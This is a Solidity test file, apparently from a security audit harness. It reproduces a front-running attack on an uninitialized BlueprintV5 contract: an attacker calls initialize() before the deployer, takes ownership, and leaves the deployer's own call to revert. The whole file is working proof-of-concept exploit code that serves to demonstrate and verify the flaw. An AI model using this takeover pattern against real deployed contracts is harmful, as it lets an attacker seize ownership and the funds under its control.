// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Deploy a fresh, uninitialized BlueprintV5 as the deployer (address(this))
        BlueprintV5 fresh = new BlueprintV5();

        // Attacker front-runs the deployer's initialize() call
        bool ok = _bypass("attackerInitializes", address(fresh), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "attacker initialize failed");

        // Ownership must now belong to the attacker, not the deployer
        assertTrue(fresh.owner() != address(this), "deployer still owner");

        // The deployer's initialize() must now revert
        (bool ok2, ) = address(fresh).call(abi.encodeWithSignature("initialize()"));
        assertFalse(ok2, "deployer initialize should revert");
    }
}
